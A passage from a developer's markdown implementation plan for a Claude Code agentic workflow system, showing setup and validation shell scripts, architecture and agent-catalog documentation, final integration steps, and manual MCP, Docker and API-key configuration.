check_command() {
  if command -v "$1" &>/dev/null; then
    echo "  OK: $1 found ($(command -v $1))"
    return 0
  else
    echo "  MISSING: $1 not found"
    return 1
  fi
}

MISSING=0
check_command git || ((MISSING++))
check_command node || ((MISSING++))
check_command npm || ((MISSING++))
check_command python || ((MISSING++))
check_command docker || ((MISSING++))

# Optional
check_command blender || echo "  NOTE: Blender is optional (for miniature pipeline)"
check_command dotnet || echo "  NOTE: .NET SDK is optional (for C# stack)"
check_command claude || echo "  RECOMMENDED: Install Claude Code CLI with 'npm i -g @anthropic-ai/claude-code'"

if [ $MISSING -gt 0 ]; then
  echo ""
  echo "ERROR: $MISSING required tools are missing. Install them and re-run."
  exit 1
fi

# Initialize git if needed
echo ""
echo "[2/8] Checking git repository..."
if [ ! -d ".git" ]; then
  git init
  echo "  Git repository initialized"
else
  echo "  Git repository already initialized"
fi

# Install orchestration dependencies
echo ""
echo "[3/8] Installing orchestration dependencies..."
cd orchestration
npm install
cd ..

# Make all hook scripts executable
echo ""
echo "[4/8] Making hook scripts executable..."
chmod +x hooks/*/*.sh 2>/dev/null || true
chmod +x scripts/*.sh 2>/dev/null || true
chmod +x scripts/blender/*.py 2>/dev/null || true
echo "  Done"

# Create local settings
echo ""
echo "[5/8] Creating local settings..."
if [ ! -f ".claude/settings.local.json" ]; then
  cat > .claude/settings.local.json << 'EOF'
{
  "permissions": {
    "allow": [
      "Bash(python -m json.tool)"
    ]
  }
}
EOF
  echo "  Created .claude/settings.local.json"
else
  echo "  .claude/settings.local.json already exists"
fi

# Create .env files from examples
echo ""
echo "[6/8] Creating environment files..."
for env_example in docker/*/.env.example; do
  env_file="${env_example%.example}"
  if [ ! -f "$env_file" ]; then
    cp "$env_example" "$env_file"
    echo "  Created $env_file"
  fi
done

# Create output directories
echo ""
echo "[7/8] Creating output directories..."
mkdir -p output/stl logging/agent-runs

# Run validation
echo ""
echo "[8/8] Running validation..."
bash scripts/validate-all.sh

echo ""
echo "========================================="
echo "  Setup Complete!"
echo "========================================="
echo ""
echo "Next steps:"
echo "  1. Install Vercel CLI: npm i -g vercel"
echo "  2. Configure MCP servers: bash scripts/install-mcp-servers.sh"
echo "  3. Start a Claude Code session in this directory"
echo "  4. Try: /status to see project status"
echo "  5. Try: /research 'topic' to test research agent"
echo "  6. Try: /meta-plan 'task' to generate an execution plan"
echo ""
```

- [ ] **Step 2: Create validate-all script**

```bash
#!/bin/bash
# scripts/validate-all.sh
# Validates the entire agentic workflow setup

set -euo pipefail

PASS=0
FAIL=0
WARN=0

check() {
  local desc="$1"
  local cmd="$2"
  if eval "$cmd" &>/dev/null; then
    echo "  PASS: $desc"
    ((PASS++))
  else
    echo "  FAIL: $desc"
    ((FAIL++))
  fi
}

warn_check() {
  local desc="$1"
  local cmd="$2"
  if eval "$cmd" &>/dev/null; then
    echo "  PASS: $desc"
    ((PASS++))
  else
    echo "  WARN: $desc"
    ((WARN++))
  fi
}

echo "Validating Agentic Workflow Setup..."
echo ""

echo "--- File Structure ---"
check "CLAUDE.md exists" "[ -f CLAUDE.md ]"
check ".claude/settings.json exists" "[ -f .claude/settings.json ]"
check "Agent definitions exist" "[ -d .claude/agents ] && [ -n \"$(ls .claude/agents/*.md 2>/dev/null)\" ]"
check "Skills exist" "[ -d .claude/skills ] && [ -n \"$(ls .claude/skills/*.md 2>/dev/null)\" ]"
check "Commands exist" "[ -d .claude/commands ] && [ -n \"$(ls .claude/commands/*.md 2>/dev/null)\" ]"
check "Hook scripts exist" "[ -d hooks ] && [ -n \"$(find hooks -name '*.sh' 2>/dev/null)\" ]"
check "Rules exist" "[ -d rules ] && [ -n \"$(find rules -name '*.md' 2>/dev/null)\" ]"
check "Templates exist" "[ -d templates ] && [ -n \"$(find templates -name '*.template' 2>/dev/null)\" ]"
check "Docker configs exist" "[ -d docker ] && [ -n \"$(find docker -name 'docker-compose.yml' 2>/dev/null)\" ]"

echo ""
echo "--- Hook Scripts ---"
for hook in hooks/*/*.sh; do
  check "Syntax OK: $hook" "bash -n $hook"
done

echo ""
echo "--- Agent Definitions ---"
for agent in .claude/agents/*.md; do
  check "Has frontmatter: $agent" "head -1 $agent | grep -q '---'"
  check "Has name field: $agent" "grep -q '^name:' $agent"
  check "Has description: $agent" "grep -q '^description:' $agent"
done

echo ""
echo "--- Orchestration ---"
check "package.json exists" "[ -f orchestration/package.json ]"
check "node_modules installed" "[ -d orchestration/node_modules ]"
warn_check "TypeScript compiles" "cd orchestration && npx tsc --noEmit 2>/dev/null"

echo ""
echo "--- Optional ---"
warn_check "Blender available" "command -v blender"
warn_check "Docker running" "docker info"
warn_check "Claude Code CLI" "command -v claude"

echo ""
echo "================================="
echo "Results: $PASS passed, $FAIL failed, $WARN warnings"
echo "================================="

[ $FAIL -eq 0 ] && echo "All required checks passed!" || echo "Some checks failed - review above."
exit $FAIL
```

- [ ] **Step 3: Make scripts executable and commit**

```bash
chmod +x scripts/setup.sh scripts/validate-all.sh
git add scripts/setup.sh scripts/validate-all.sh
git commit -m "feat: add setup and validation scripts for one-time project initialization"
```

---

### Task 9.2: Create Documentation

**Files:**
- Create: `docs/architecture.md`
- Create: `docs/agent-catalog.md`

- [ ] **Step 1: Create architecture overview**

```markdown
# Agentic Workflow System - Architecture

## Overview
Multi-layered agent orchestration system for Streck's internal app development,
inspired by Stripe's Minions blueprint pattern.

## Architecture Layers

```
+---------------------------------------------------+
|                  User Interface                     |
|  Claude Code CLI  |  Skills  |  Slash Commands     |
+---------------------------------------------------+
|              Hook System (24 events)                |
|  PreToolUse | PostToolUse | SessionStart | Stop     |
+---------------------------------------------------+
|           Agent Orchestration Layer                  |
|  Meta-Prompter → Plan → Execute → Validate          |
+---------------------------------------------------+
|              Subagent Pool                           |
|  researcher | code-reviewer | test-runner | ...     |
|  dotnet-dev | python-dev | react-dev | sql | docker |
|  blender-designer | stl-validator | security        |
+---------------------------------------------------+
|              MCP Integration Layer                   |
|  GitHub | PostgreSQL | Filesystem | Memory          |
+---------------------------------------------------+
|           Docker Development Environments            |
|  .NET + SQL Server | Python + PostgreSQL | Blender  |
+---------------------------------------------------+
|              Rules & Templates                       |
|  Coding Standards | Security Rules | Code Templates |
+---------------------------------------------------+
```

## Blueprint Pattern (from Stripe's Minions)
The system uses a hybrid workflow combining deterministic nodes with agentic
decision-making:
- **Deterministic nodes**: Linting, branch creation, CI execution
- **Agentic nodes**: Architecture, implementation, debugging, review
- **Maximum 2 CI rounds**: Prevent infinite agent loops (diminishing returns)
- **Shift left**: Validate early (hooks, linters) before expensive operations
```

- [ ] **Step 2: Create agent catalog**

```markdown
# Agent Catalog

## Core Agents
| Agent | Model | Tools | Purpose |
|-------|-------|-------|---------|
| researcher | haiku | Read, Glob, Grep, Bash, Web | Deep topic research |
| code-reviewer | sonnet | Read, Grep, Glob, Bash | Code quality review |
| test-runner | sonnet | Bash, Read, Grep, Glob | Test execution & analysis |
| architect | opus | Read, Grep, Glob, Bash, Web | System design |
| debugger | sonnet | Read, Edit, Bash, Grep, Glob | Bug diagnosis & fix |
| security-scanner | sonnet | Read, Grep, Glob, Bash | Vulnerability scanning |
| meta-prompter | opus | Read, Grep, Glob, Bash | Prompt generation & planning |
| qa-orchestrator | sonnet | Read, Grep, Glob, Bash, Agent | QA pipeline coordination |

## Tech-Stack Agents
| Agent | Model | Stack | Purpose |
|-------|-------|-------|---------|
| dotnet-developer | sonnet | C#/.NET | .NET code generation |
| python-developer | sonnet | Python | Python code generation |
| react-developer | sonnet | React/TS | React code generation |
| sql-specialist | sonnet | SQL | Database design & queries |
| docker-ops | sonnet | Docker | Container management |
| git-ops | haiku | Git | Branch & PR management |
| doc-writer | haiku | All | Documentation generation |

## Hobby Agents
| Agent | Model | Purpose |
|-------|-------|---------|
| blender-designer | sonnet | 3D miniature design & STL generation |
| stl-validator | haiku | Mesh validation for 3D printing |
```

- [ ] **Step 3: Commit documentation**

```bash
git add docs/
git commit -m "docs: add architecture overview and agent catalog"
```

---

### Task 9.3: Final Integration & Validation

- [ ] **Step 1: Run the full validation suite**

Run: `cd C:/Users/ethan/AIEngineering/Agentic-Workflow && bash scripts/validate-all.sh`
Expected: All required checks pass (warnings for optional tools OK)

- [ ] **Step 2: Verify hook system by testing bash validation**

Run: `cd C:/Users/ethan/AIEngineering/Agentic-Workflow && bash tests/hooks/test-validate-bash.sh`
Expected: All hook tests pass

- [ ] **Step 3: Verify TypeScript orchestration compiles**

Run: `cd C:/Users/ethan/AIEngineering/Agentic-Workflow/orchestration && npx tsc --noEmit`
Expected: No type errors

- [ ] **Step 4: Create final commit with all remaining files**

```bash
cd C:/Users/ethan/AIEngineering/Agentic-Workflow
git add -A
git status
git commit -m "feat: complete agentic workflow system setup with all agents, hooks, rules, templates, and orchestration"
```

- [ ] **Step 5: Verify git log shows clean history**

Run: `git log --oneline`
Expected: Clean sequence of commits showing progressive build-up

---

## Post-Setup: Manual Configuration Steps

These steps require user interaction and cannot be automated:

### MCP Server Configuration
```bash
# Install Claude Code CLI (if not already installed)
npm i -g @anthropic-ai/claude-code

# Add MCP servers
claude mcp add github -- npx -y @modelcontextprotocol/server-github
claude mcp add filesystem -- npx -y @modelcontextprotocol/server-filesystem .
claude mcp add memory -- npx -y @modelcontextprotocol/server-memory

# If PostgreSQL is running:
claude mcp add postgres -- npx -y @modelcontextprotocol/server-postgres

# If Obsidian is installed:
claude mcp add obsidian -- npx -y @modelcontextprotocol/server-filesystem "/path/to/vault"

# If Blender MCP server exists:
# Search for community Blender MCP servers and install
```

### Docker Environment Setup
```bash
# For .NET development:
cd docker/dotnet && docker-compose up -d

# For Python development:
cd docker/python && docker-compose up -d

# For Blender rendering:
cd docker/blender && docker build -t blender-headless .
```

### Claude Code API Key
```bash
# Set Anthropic API key for Agent SDK
export ANTHROPIC_API_KEY=your-api-key

# Or for programmatic use:
echo 'ANTHROPIC_API_KEY=your-key' >> orchestration/.env
```

---

## Summary

This plan creates a comprehensive agentic coding workflow system with:

- **17 specialized subagents** covering research, development, review, security, and 3D design
- **5 skills** for common workflows (research, validate, branch, meta-plan, QA)
- **3 slash commands** for quick operations (status, lint, test)
- **24 hook integration points** with 5 active hooks (bash validation, rules enforcement, logging, stack detection, QA gate)
- **Coding rules** for 4 tech stacks (global, .NET, Python, React)
- **Code templates** for all 3 application stacks
- **Docker environments** for .NET/SQL Server, Python/PostgreSQL, and Blender
- **MCP integration** for GitHub, PostgreSQL, filesystem, memory, and Playwright
- **Orchestration engine** with meta-prompting, parallel execution, and structured outputs
- **Blender/STL pipeline** for Warhammer and Middle Earth miniature design
- **Validation suite** for continuous quality assurance
- **Structured logging** for agent observability

Total tasks: 17 | Total steps: ~100+
